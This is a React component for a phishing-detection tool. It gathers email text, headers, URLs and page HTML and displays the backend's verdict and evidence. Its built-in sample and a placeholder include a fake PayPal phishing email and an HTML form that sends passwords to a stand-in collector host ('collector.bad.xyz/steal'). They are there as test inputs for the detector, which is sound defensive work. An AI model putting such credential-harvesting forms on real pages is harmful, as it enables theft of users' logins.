import { useState } from 'react'
import {
  AlertCircle,
  CheckCircle2,
  Code2,
  FileUp,
  FlaskConical,
  Globe,
  Layers,
  Loader2,
  Mail,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
} from 'lucide-react'
import { analyzeEml, analyzeMultimodal } from '../api/client.js'

const SAMPLE_MULTIMODAL = {
  subject: 'Urgent PayPal Account Verification',
  sender: 'security@paypal-alert.xyz',
  content:
    'Dear Customer,\n\nYour PayPal account will be suspended today. Verify your account immediately at http://fake-paypal.xyz/login.',
  url: 'http://fake-paypal.xyz/login',
  headersText:
    'From: Security <security@paypal.com>\nReply-To: attacker@paypal-alert.xyz\nAuthentication-Results: mx.example.com; spf=fail; dkim=pass; dmarc=fail',
  htmlContent:
    '<form action="https://collector.bad.xyz/steal"><input type="password" name="pw"></form><script>eval("x")</script>',
}

function parseHeadersText(raw) {
  const headers = {}
  raw
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean)
    .forEach((line) => {
      const idx = line.indexOf(':')
      if (idx === -1) return
      const key = line.slice(0, idx).trim()
      const val = line.slice(idx + 1).trim()
      if (!key || !val) return
      if (!headers[key]) headers[key] = []
      headers[key].push(val)
    })
  return Object.keys(headers).length ? headers : null
}

function StatusPill({ label, active }) {
  return (
    <span
      className={`inline-flex items-center gap-1.5 rounded-sm border px-2.5 py-1 text-[11px] font-semibold uppercase tracking-wide ${
        active
          ? 'border-[#54745A]/40 bg-[#54745A]/10 text-[#3B5540]'
          : 'border-[#D5D3C8] bg-[#F6F5F0] text-[#6B746C]'
      }`}
    >
      <span className={`h-1.5 w-1.5 rounded-full ${active ? 'bg-[#54745A]' : 'bg-[#9CA3AF]'}`} />
      {label}: {active ? 'Available' : 'Missing'}
    </span>
  )
}

export default function MultimodalPanel() {
  const [subject, setSubject] = useState('')
  const [sender, setSender] = useState('')
  const [content, setContent] = useState('')
  const [url, setUrl] = useState('')
  const [headersText, setHeadersText] = useState('')
  const [htmlContent, setHtmlContent] = useState('')
  const [emlFile, setEmlFile] = useState(null)
  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [result, setResult] = useState(null)

  const handleSample = () => {
    setSubject(SAMPLE_MULTIMODAL.subject)
    setSender(SAMPLE_MULTIMODAL.sender)
    setContent(SAMPLE_MULTIMODAL.content)
    setUrl(SAMPLE_MULTIMODAL.url)
    setHeadersText(SAMPLE_MULTIMODAL.headersText)
    setHtmlContent(SAMPLE_MULTIMODAL.htmlContent)
    setEmlFile(null)
    setError('')
  }

  const handleClear = () => {
    setSubject('')
    setSender('')
    setContent('')
    setUrl('')
    setHeadersText('')
    setHtmlContent('')
    setEmlFile(null)
    setError('')
    setResult(null)
  }

  const handleSubmit = async (e) => {
    e.preventDefault()
    if (!emlFile && !content.trim() && !url.trim() && !headersText.trim() && !htmlContent.trim()) {
      setError('Provide at least one input: an .eml file, email text, URL, headers, or HTML.')
      return
    }
    setLoading(true)
    setError('')
    setResult(null)
    try {
      const data = emlFile
        ? await analyzeEml(emlFile, { url, htmlContent })
        : await analyzeMultimodal({
            subject,
            sender,
            content,
            url: url.trim() || null,
            html_content: htmlContent.trim() || null,
            headers: parseHeadersText(headersText),
          })
      setResult(data)
    } catch (err) {
      setError(err.message || 'Unable to run multimodal analysis. Verify the backend is running.')
    } finally {
      setLoading(false)
    }
  }

  const verdictStyle =
    result?.verdict === 'phishing'
      ? 'border-t-4 border-t-[#B85D50]'
      : result?.verdict === 'legitimate'
        ? 'border-t-4 border-t-[#54745A]'
        : 'border-t-4 border-t-[#C58A4B]'

  return (
    <div className="space-y-6">
      <form
        onSubmit={handleSubmit}
        className="rounded-sm border border-[#D5D3C8] bg-[#FCFBF8] p-4 shadow-xs sm:p-7"
      >
        <div className="grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              <FileUp size={13} /> Upload .eml File <span className="font-normal normal-case text-[#5E685F]">(optional)</span>
            </label>
            <input
              type="file"
              accept=".eml,message/rfc822"
              onChange={(e) => setEmlFile(e.target.files?.[0] || null)}
              className="w-full rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3 py-2 text-xs text-[#202820] file:mr-3 file:rounded-sm file:border-0 file:bg-[#54745A] file:px-2.5 file:py-1 file:text-xs file:font-medium file:text-[#F6F5F0]"
            />
          </div>

          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              <Globe size={13} /> Destination URL <span className="font-normal normal-case text-[#5E685F]">(optional)</span>
            </label>
            <input
              type="text"
              value={url}
              onChange={(e) => setUrl(e.target.value)}
              placeholder="e.g. http://fake-paypal.xyz/login"
              className="w-full rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2 text-sm text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
            />
          </div>
        </div>

        <div className="mt-4 grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              Email Subject <span className="font-normal normal-case text-[#5E685F]">(optional)</span>
            </label>
            <input
              type="text"
              value={subject}
              onChange={(e) => setSubject(e.target.value)}
              placeholder="e.g. Urgent Account Verification"
              className="w-full rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2 text-sm text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              Sender <span className="font-normal normal-case text-[#5E685F]">(optional)</span>
            </label>
            <input
              type="text"
              value={sender}
              onChange={(e) => setSender(e.target.value)}
              placeholder="e.g. security@paypal-alert.xyz"
              className="w-full rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2 text-sm text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
            />
          </div>
        </div>

        <div className="mt-4">
          <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[#434D44]">
            <Mail size={13} /> Email Body <span className="font-normal normal-case text-[#5E685F]">(optional if uploading .eml or URL/HTML)</span>
          </label>
          <textarea
            rows={4}
            value={content}
            onChange={(e) => setContent(e.target.value)}
            placeholder="Paste email text here..."
            className="w-full resize-y rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2.5 text-sm text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
          />
        </div>

        <div className="mt-4 grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              Raw Email Headers <span className="font-normal normal-case text-[#5E685F]">(SPF/DKIM/DMARC, Reply-To)</span>
            </label>
            <textarea
              rows={4}
              value={headersText}
              onChange={(e) => setHeadersText(e.target.value)}
              placeholder={'From: security@paypal.com\nReply-To: attacker@evil.xyz\nAuthentication-Results: mx; spf=fail; dmarc=fail'}
              className="w-full resize-y rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2 font-mono text-xs text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[#434D44]">
              <Code2 size={13} /> Website HTML <span className="font-normal normal-case text-[#5E685F]">(static DOM inspection)</span>
            </label>
            <textarea
              rows={4}
              value={htmlContent}
              onChange={(e) => setHtmlContent(e.target.value)}
              placeholder={'<form action="https://collector.bad.xyz"><input type="password"></form>'}
              className="w-full resize-y rounded-sm border border-[#D5D3C8] bg-[#F6F5F0] px-3.5 py-2 font-mono text-xs text-[#202820] placeholder-[#6B746C] focus:border-[#54745A] focus:outline-none"
            />
          </div>
        </div>

        {error && (
          <div className="mt-4 flex items-start gap-2 rounded-sm border border-[#B85D50]/40 bg-[#B85D50]/10 px-4 py-3 text-sm text-[#8F3C31]">
            <AlertCircle size={16} className="mt-0.5 shrink-0" />
            <span>{error}</span>
          </div>
        )}

        <div className="mt-5 flex flex-col gap-3 sm:flex-row sm:items-center sm:justify-between">
          <div className="flex flex-col gap-2.5 sm:flex-row">
            <button
              type="submit"
              disabled={loading}
              className="inline-flex items-center justify-center gap-2 rounded-md bg-[#54745A] px-5 py-2.5 text-sm font-medium text-[#F6F5F0] transition-colors hover:bg-[#3F5944] disabled:opacity-70"
            >
              {loading ? <Loader2 size={16} className="animate-spin" /> : <Layers size={16} />}
              {loading ? 'Analysing...' : 'Run Multimodal Analysis'}
            </button>
            <button
              type="button"
              onClick={handleClear}
              disabled={loading}
              className="inline-flex items-center justify-center gap-1.5 rounded-md border border-[#D5D3C8] bg-[#FCFBF8] px-4 py-2.5 text-sm font-medium text-[#434D44] hover:bg-[#E8E7DF]"
            >
              <RotateCcw size={15} />
              Clear
            </button>
          </div>

          <button
            type="button"
            onClick={handleSample}
            disabled={loading}
            className="inline-flex items-center justify-center gap-1.5 rounded-md border border-[#C58A4B]/50 bg-[#C58A4B]/10 px-4 py-2.5 text-sm font-medium text-[#7C5020] hover:bg-[#C58A4B]/20"
          >
            <FlaskConical size={15} />
            Load Multimodal Sample
          </button>
        </div>
      </form>

      {result && (
        <section className="space-y-5" aria-label="Multimodal analysis results">
          <div className={`rounded-sm border border-[#D5D3C8] bg-[#FCFBF8] p-5 sm:p-7 ${verdictStyle}`}>
            <div className="flex flex-wrap items-center justify-between gap-3 border-b border-[#E8E7DF] pb-4">
              <div>
                <p className="text-xs font-semibold uppercase tracking-wider text-[#5E685F]">
                  Multimodal Verdict &middot; Uncertainty: {result.uncertainty_state}
                </p>
                <h2 className="mt-1 text-2xl font-bold uppercase text-[#202820]">{result.verdict}</h2>
              </div>
              {result.probability_phishing !== null && result.probability_phishing !== undefined && (
                <div className="text-right">
                  <p className="text-xs text-[#5E685F]">
                    {result.calibration_applied ? 'Calibrated Probability' : 'Model Probability'}
                  </p>
                  <p className="text-2xl font-bold text-[#202820]">
                    {(result.probability_phishing * 100).toFixed(1)}%
                  </p>
                </div>
              )}
            </div>

            <p className="mt-4 text-sm text-[#434D44]">{result.explanation}</p>

            <div className="mt-4 flex flex-wrap gap-2">
              {Object.entries(result.modality_availability || {}).map(([name, active]) => (
                <StatusPill key={name} label={name} active={Boolean(active)} />
              ))}
            </div>
          </div>

          {/* Consistency Checks */}
          <div className="rounded-sm border border-[#D5D3C8] bg-[#FCFBF8] p-5 sm:p-6">
            <h3 className="text-base font-bold text-[#202820]">Cross-Modal Consistency Checks</h3>
            <div className="mt-3 space-y-2.5">
              {(result.consistency_checks || []).map((chk) => (
                <div
                  key={chk.check_name}
                  className="flex items-start gap-2.5 rounded-sm border border-[#E8E7DF] bg-[#F6F5F0] px-3.5 py-2.5 text-sm"
                >
                  {chk.status === 'inconsistent' ? (
                    <ShieldAlert size={16} className="mt-0.5 shrink-0 text-[#B85D50]" />
                  ) : chk.status === 'consistent' ? (
                    <CheckCircle2 size={16} className="mt-0.5 shrink-0 text-[#54745A]" />
                  ) : (
                    <ShieldCheck size={16} className="mt-0.5 shrink-0 text-[#C58A4B]" />
                  )}
                  <div className="min-w-0">
                    <p className="font-semibold text-[#202820]">
                      {chk.check_name} <span className="text-xs font-normal uppercase text-[#5E685F]">({chk.status})</span>
                    </p>
                    <p className="text-xs text-[#434D44]">{chk.description}</p>
                  </div>
                </div>
              ))}
            </div>
          </div>

          {/* Evidence by Modality */}
          <div className="rounded-sm border border-[#D5D3C8] bg-[#FCFBF8] p-5 sm:p-6">
            <h3 className="text-base font-bold text-[#202820]">Extracted Evidence</h3>
            {result.evidence?.length ? (
              <div className="mt-3 grid gap-2.5 sm:grid-cols-2">
                {result.evidence.map((ev, idx) => (
                  <div
                    key={idx}
                    className="rounded-sm border border-[#E8E7DF] bg-[#F6F5F0] px-3.5 py-2.5 text-xs"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="font-semibold uppercase text-[#5E685F]">{ev.modality}</span>
                      <span className="rounded-sm border border-[#D5D3C8] bg-[#FCFBF8] px-1.5 py-0.5 text-[10px] font-medium uppercase text-[#434D44]">
                        {ev.direction}
                      </span>
                    </div>
                    <p className="mt-1 font-medium text-[#202820]">{ev.feature}</p>
                    <p className="mt-0.5 text-[#434D44]">{ev.description}</p>
                  </div>
                ))}
              </div>
            ) : (
              <p className="mt-2 text-sm text-[#5E685F]">No notable risk or authentication evidence extracted.</p>
            )}
          </div>
        </section>
      )}
    </div>
  )
}
